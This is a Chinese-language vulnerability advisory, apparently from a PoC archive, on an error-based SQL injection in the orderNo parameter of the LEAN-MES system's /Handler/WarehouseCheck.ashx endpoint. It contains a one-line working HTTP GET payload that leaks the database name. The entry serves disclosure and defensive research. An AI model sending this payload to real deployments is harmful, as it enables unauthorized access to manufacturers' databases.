---
title: 深科特 LEAN-MES系统 /Handler/WarehouseCheck.ashx SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 深科特
product: 深科特LEAN MES系统
published: '2026-02-06'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/QcYmIA0m1Fp7HpdhXra-buGPLHLKbxkX0lq8uEw3B6ZUP_tnz0dnnzXRtBvIfYeyImkKtizPt6qXnsRGqRke-Qfp2lVHvNIZmdr7760Qul3bNfPM5pUufxNVHDy0H6NSTA
references:
- https://www.cnblogs.com/AutumnLonging/p/19542536
- https://www.gm7.org/archives/35175
- https://www.ddpoc.com/DVB-2026-10732.html
- https://security.zone.ci/secarticles/wx/490377.html
- https://cn-sec.com/archives/tag/leanmes
---

# 深科特 LEAN-MES系统 /Handler/WarehouseCheck.ashx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QcYmIA0m1Fp7HpdhXra-buGPLHLKbxkX0lq8uEw3B6ZUP_tnz0dnnzXRtBvIfYeyImkKtizPt6qXnsRGqRke-Qfp2lVHvNIZmdr7760Qul3bNfPM5pUufxNVHDy0H6NSTA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：深科特LEAN MES系统
- **收录日期**：2026-02-06
- **PoC 状态**：Public

## 描述

深科特LEAN-MES系统的/Handler/WarehouseCheck.ashx接口在处理orderNo参数时，未对用户输入的SQL语句进行有效过滤和校验，存在报错型SQL注入漏洞。攻击者可通过构造恶意的SQL注入语句，利用该漏洞非法获取数据库敏感信息，甚至执行任意SQL命令。

## PoC

```http
GET /Handler/WarehouseCheck.ashx?api=GetGrnInfoList&orderNo=1'+AND+CONVERT(int,+db_name())=0--+keHv&itemCode=1 HTTP/1.1
```

独立文件：[`pocs/2026/2026_深科特-lean-mes系统-handler-warehousecheck-ashx-sql-注入漏洞.http`](../../pocs/2026/2026_深科特-lean-mes系统-handler-warehousecheck-ashx-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://www.cnblogs.com/AutumnLonging/p/19542536
- https://www.gm7.org/archives/35175
- https://www.ddpoc.com/DVB-2026-10732.html
- https://security.zone.ci/secarticles/wx/490377.html
- https://cn-sec.com/archives/tag/leanmes
